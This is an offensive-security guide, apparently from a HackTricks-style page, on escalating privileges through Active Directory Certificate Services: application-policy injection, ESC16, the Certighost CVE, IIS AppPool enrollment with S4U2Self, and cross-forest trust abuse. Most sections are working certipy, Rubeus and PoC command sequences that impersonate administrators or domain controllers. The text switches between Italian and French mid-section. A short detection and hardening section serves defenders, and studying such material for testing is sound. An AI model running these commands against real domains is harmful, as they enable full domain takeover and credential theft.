#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Scenario A: impersonificazione diretta tramite Schannel

**Passaggio 1: richiedere un certificato inserendo la policy applicativa «Client Authentication» e l’UPN del target.** L’attaccante `attacker@corp.local` prende di mira `administrator@corp.local` usando il modello V1 «WebServer» (che consente al richiedente di specificare il subject).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: il modello V1 vulnerabile con l’opzione «Enrollee supplies subject».
- `-application-policies 'Client Authentication'`: inserisce l’OID `1.3.6.1.5.5.7.3.2` nell’estensione Application Policies della CSR.
- `-upn 'administrator@corp.local'`: imposta l’UPN nel SAN per l’impersonificazione.

**Passaggio 2: autenticarsi tramite Schannel (LDAPS) usando il certificato ottenuto.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Scénario B : usurpation d’identité via PKINIT/Kerberos par abus d’un agent d’inscription

**Étape 1 : Demander un certificat à partir d’un modèle V1 (avec « Le demandeur fournit le sujet »), en y injectant la stratégie d’application « Agent de demande de certificat ».** Ce certificat est destiné à l’attaquant (`attacker@corp.local`) afin qu’il devienne un agent d’inscription. Aucun UPN n’est spécifié ici pour l’identité propre de l’attaquant, car l’objectif est d’obtenir les capacités d’un agent.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'` : injecte l’OID `1.3.6.1.4.1.311.20.2.1`.

**Étape 2 : Utiliser le certificat de l’« agent » pour demander un certificat au nom d’un utilisateur privilégié cible.** Cette étape ressemble à ESC3 : elle utilise le certificat de l’étape 1 comme certificat d’agent.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Étape 3 : S’authentifier en tant qu’utilisateur privilégié à l’aide du certificat « au nom de ».**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Extension de sécurité désactivée sur l’autorité de certification (globalement) - ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Spiegazione

**ESC16 (élévation de privilèges via l’absence de l’extension szOID_NTDS_CA_SECURITY_EXT)** désigne la suppression, à l’échelle de l’autorité de certification, de l’extension SID **szOID_NTDS_CA_SECURITY_EXT** . Il s’agit d’un indicateur de configuration, et non d’une preuve qu’un certificat peut servir à s’authentifier en tant qu’un autre compte. L’usurpation d’identité nécessite également le contrôle des attributs ou du mappage du compte concerné, un modèle d’authentification client auquel il est possible de s’inscrire, ainsi qu’un chemin de mappage de certificat accepté par le contrôleur de domaine ou le service concerné. Un KDC corrigé en mode Full Enforcement rejette les certificats sans extension SID, sauf s’ils disposent d’un autre mappage fort ; la procédure Kerberos reposant uniquement sur l’UPN ci-dessous s’applique aux anciens KDC ou à ceux en mode de compatibilité qui acceptent encore un mappage faible. Voir les [recommandations de Microsoft sur le mappage des certificats et l’application des stratégies](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Vous pouvez également consulter cet article pour en savoir plus sur le principe en détail :https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Abuso

L’exemple historique Kerberos reposant uniquement sur l’UPN ci-dessous est basé sur la [documentation ESC16 de Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Il nécessite un KDC qui accepte encore le mappage faible ainsi obtenu ; `StrongCertificateBindingEnforcement=1` n’est plus une dérogation prise en charge depuis la mise à jour de sécurité Windows du 9 septembre 2025.<sup>[[14]](#references)</sup>

Pour déterminer si l’environnement Active Directory Certificate Services (AD CS) est vulnérable à **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Étape 1 : Lire l’UPN initial du compte victime (facultatif, pour la restauration).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Étape 2 : Remplacer l’UPN du compte victime par le `sAMAccountName` de l’administrateur cible.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Étape 3 : (Si nécessaire) Obtenir les identifiants du compte « victime » (par exemple, via Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Étape 4 : Demander un certificat en tant qu’utilisateur « victime » à partir d’un modèle d’authentification client auquel le compte peut s’inscrire (par exemple, « User ») sur l’autorité de certification configurée pour ESC16.** L’autorité de certification omet l’extension de sécurité SID du certificat émis, mais cela ne suffit pas à établir un mappage d’authentification exploitable. Définir la variable d’environnement du cache d’identifiants Kerberos (commande shell) :

```bash
export KRB5CCNAME=victim.ccache
```

Quindi richiedi il certificato:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Passaggio 5: ripristina il nome UPN dell'account «vittima».**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Passaggio 6: su un KDC meno recente o in modalità di compatibilità che accetta questa mappatura debole, autenticati come amministratore di destinazione.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Sostituzione dell'identità tramite callback rogue LDAP/LSA chase (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Spiegazione

**Certighost** sfrutta un **percorso di callback / chase di registrazione AD CS** in cui la CA si fida degli attributi della richiesta forniti dal richiedente per risolvere l'identità da inserire nel certificato emesso. Nel PoC pubblico, la richiesta appositamente creata include:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: host/IP controllato dall'aggressore che la CA contatterà
- **`rmd`**: il **nome DNS del controller di dominio di destinazione** da impersonare

Se la CA segue quel chase, si connetterà all'aggressore tramite **SMB/LSA (`445`)** e **LDAP (`389`)**. L'aggressore usa un **account macchina reale** (solitamente creato tramite l'impostazione predefinita **`ms-DS-MachineAccountQuota`**) affinché la sessione di callback si autentichi come entità di dominio valida, ma i servizi rogue restituiscono invece gli attributi di identità del **DC di destinazione** :

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Se la CA **non associa crittograficamente l'identità restituita all'entità principale autenticata nella callback**, può emettere un certificato per il **controller di dominio** anche se la sessione si è autenticata con l'account macchina controllato dall'aggressore. Questo rende il bug concettualmente diverso da **Certifried**: invece di riscrivere attributi AD come `dNSHostName`, l'aggressore **sostituisce i dati d'identità durante la risoluzione della callback della CA**.<sup>[[2]](#references)</sup>

**Prerequisiti utili:**

- **Credenziali di dominio** con privilegi limitati
- Possibilità di **creare o riutilizzare un account computer**
- Raggiungibilità di rete dalla **CA** alle **porte `389` e `445`** controllate dall'aggressore
- Percorso di richiesta della CA vulnerabile/non aggiornato (l'aggiornamento Microsoft del **14 luglio 2026** ha aggiunto la **convalida del DC per `cdc`** e un **confronto dei SID risolti**)

Il file **`.pfx`** risultante può quindi essere usato per **PKINIT**, generando un file **`.ccache`** e, nel flusso del PoC pubblicato, l'**hash NT del DC di destinazione**, che di norma è sufficiente per la **compromissione completa del dominio**.

### <span class="translation-source-anchor" id="abuse-9"></span>Abuso

Il PoC pubblico automatizza l'intera catena:<sup>[[1]](#references)</sup>

1. Creare o riutilizzare un **account macchina** controllato dall'aggressore.
2. Avviare **listener LDAP e SMB/LSA rogue** sulle porte `389` e `445`.
3. Invia una richiesta di certificato contenente gli attributi **`cdc`** controllati dall’attaccante e **`rmd`** di destinazione.
4. Fai autenticare la CA ai listener canaglia come account computer controllato, ma rispondi alle ricerche d’identità con gli attributi del **DC di destinazione** .
5. Ricevi un **certificato DC** firmato dalla CA, quindi usalo per **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Flag di runtime utili del PoC:

- `--listener <ip>`: scegli esplicitamente l’IP di callback pubblicizzato in `cdc`
- `--computer-name <NAME$>`: riutilizza un account computer esistente invece di crearne uno nuovo

**Note operative:**

- Il PoC richiede **root** perché si associa alle **porte privilegiate** `389` e `445`.
- Un exploit riuscito scrive localmente un **DC `.pfx`** e una **cache `.ccache` Kerberos** .
- Poiché il certificato è associato a un **account di controller di dominio**, le azioni successive possono includere l’**autenticazione Kerberos basata su certificato**, **DCSync** e il riutilizzo dell’**hash NT del computer** recuperato.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Registrazione di IIS AppPool come Administrator sullo stesso host

Un pool IIS eseguito come `ApplicationPoolIdentity` usa l’**account computer** del proprio host per accedere alle risorse di rete in uscita. Pertanto, l’esecuzione di codice come `IIS AppPool\<POOL>` rimane con privilegi bassi nel token locale, ma può inviare una richiesta AD CS che la CA autentica come `HOST$`; si tratta di una transizione dell’identità in uscita, non di impersonificazione del token né di un’elevazione locale di tipo Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Questa catena richiede un host IIS aggiunto al dominio, una CA aziendale raggiungibile tramite RPC, un modello di autenticazione computer pubblicato per il quale il computer disponga dei diritti di registrazione, il supporto PKINIT e la raggiungibilità di KDC/SMB. Un’identità personalizzata del pool cambia il principal in uscita: verifica quindi che il pool utilizzi effettivamente `ApplicationPoolIdentity` prima di presumere che sia `HOST$`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Registrazione con chiave controllata dall’attaccante

Genera la coppia di chiavi e la CSR lontano dal server IIS e conserva la chiave privata. Invia **solo la CSR** dal worker compromesso. Il [PoC ASPX Certi-Bhai](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) istanzia `CertificateAuthority.Request`, imposta `CertificateTemplate:Machine`, chiama `ICertRequest::Submit` e restituisce il certificato emesso. Usa la stringa di configurazione della CA `CAHOST\CA-NAME`; un normale modello `Machine` ricava il subject da AD, quindi non sono necessari dati subject/SAN forniti dal richiedente.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Associa il certificato restituito alla **chiave corrispondente conservata**. `certutil -MergePFX machine_cert.cer machine_cert.pfx` funziona solo se Windows può già associare il certificato a una chiave privata accessibile; per file PEM separati, crea esplicitamente un PKCS#12:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Usa il PFX per PKINIT e conserva il TGT del computer restituito in formato base64, invece di iniettarlo subito:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>Sostituzione del servizio sullo stesso host con S4U2Self

S4U2Self consente a un servizio di ottenere un ticket **per sé stesso** contenente i dati di autorizzazione di un altro utente. Con il TGT del computer, Rubeus può richiedere quel ticket per un utente privilegiato, riscrivere il nome del servizio nel KRB-CRED restituito impostandolo su CIFS e iniettarlo. È il primitivo locale «delega a sé stesso»: non richiede S4U2Proxy né una voce `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Il ticket sostituito è utilizzabile solo dai servizi sullo **stesso account/chiave del computer** (qui, CIFS su `HOST`). Non è un ticket Administrator riutilizzabile su altri computer del dominio. Inoltre, il risultato mostrato consiste nell'accesso privilegiato SMB/al file system come Administrator; per ottenere un processo locale `NT AUTHORITY\SYSTEM` è comunque necessario un passaggio separato di esecuzione remota.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Rilevamento e rafforzamento della sicurezza

- Sulla CA, correla gli eventi di Certification Services **4886** (richiesta ricevuta) e **4887** (rilasciata) per individuare richieste inattese di modelli `Machine` da parte degli account dei server IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- Sui DC, l'evento **4768** include i campi del certificato quando viene usata la preautenticazione tramite certificato; genera un avviso per le richieste PKINIT TGT insolite relative ad account di server Web. Esamina quindi le richieste **4769** che coinvolgono un'identità privilegiata impersonata e lo stesso host. Poiché Rubeus `/altservice` riscrive lato client il nome del servizio nel KRB-CRED, non è necessario che il nome del servizio in 4769 lato DC sia `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Indaga su `w3wp.exe` che raggiunge endpoint RPC della CA, creazione inattesa di file ASPX, accessi autenticati Kerberos alle condivisioni amministrative e attività di estrazione di segreti. Limita, ove possibile, l'accesso dal livello applicativo a RPC della CA, KDC e SMB e rimuovi i diritti di registrazione dei computer o i modelli di autenticazione macchina non necessari a livello operativo.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Compromissione delle foreste tramite certificati, spiegata con la forma passiva

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Rottura dei trust tra foreste da parte di CA compromesse

La configurazione per la **registrazione tra foreste** è resa relativamente semplice. Il **certificato della CA radice** della foresta delle risorse viene **pubblicato nelle foreste degli account** dagli amministratori, mentre i certificati delle **CA aziendali** della foresta delle risorse vengono **aggiunti ai contenitori `NTAuthCertificates` e AIA in ciascuna foresta degli account**. In altre parole, questa configurazione conferisce alla **CA della foresta delle risorse il controllo completo** su tutte le altre foreste per le quali gestisce la PKI. Se questa CA venisse **compromessa dagli aggressori**, questi potrebbero **falsificare i certificati** di tutti gli utenti sia della foresta delle risorse sia delle foreste degli account, infrangendo così il confine di sicurezza della foresta.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Privilegi di registrazione concessi a entità esterne

Negli ambienti con più foreste è necessario prestare attenzione alle CA aziendali che **pubblicano modelli di certificato** che consentono agli **utenti autenticati o alle entità esterne** (utenti/gruppi esterni alla foresta di appartenenza della CA aziendale) **diritti di registrazione e modifica**.\
In seguito all'autenticazione attraverso un trust, AD aggiunge il **SID Authenticated Users** al token dell'utente. Pertanto, se un dominio dispone di una CA aziendale con un modello che **consente agli utenti autenticati diritti di registrazione**, un utente di un'altra foresta potrebbe potenzialmente **registrarsi usando quel modello**. Analogamente, se un modello **concede esplicitamente diritti di registrazione a un'entità esterna**, viene così **creata una relazione di controllo degli accessi tra foreste**, che consente a un'entità di una foresta di **registrarsi usando un modello di un'altra foresta**.

Entrambi gli scenari comportano un **aumento della superficie di attacco** da una foresta all’altra. Un attaccante potrebbe sfruttare le impostazioni del modello di certificato per ottenere privilegi aggiuntivi in un dominio esterno.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Repository PoC di aniqfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n - Analisi tecnica di Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – Blog di SpecterOps](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Certified Pre-Owned: abuso di Active Directory Certificate Services](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, interfaccia grafica di BloodHound, nuovi metodi di autenticazione e richiesta e altro](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Shadow Credentials: abuso della mappatura degli account tramite Key Trust per il furto degli account](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – La storia dell’uso (improprio) di Enhanced Key](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – Relay verso AD Certificate Services tramite RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: accesso alla shell della CA di ADCS con YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – Tecnica di abuso ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – Tecnica di abuso ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Wiki di Certipy – Escalation dei privilegi (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: non è l’ennesima vulnerabilità ESC di AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: configurazione errata e sfruttamento](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – Rivisitazione di “Delegate 2 Thyself”](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – PoC di enrollment IIS AD CS](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – Escalation dei privilegi da IIS AppPool tramite l’endpoint RPC di AD CS](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – Identità dei pool di applicazioni](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Specifiche aperte Microsoft – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – comando pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – Servizi di certificazione di audit](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – Evento 4768: è stato richiesto un ticket di autenticazione Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – Evento 4769: è stato richiesto un ticket di servizio Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – toolkit PowerShell per lo sfruttamento di AD CS](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
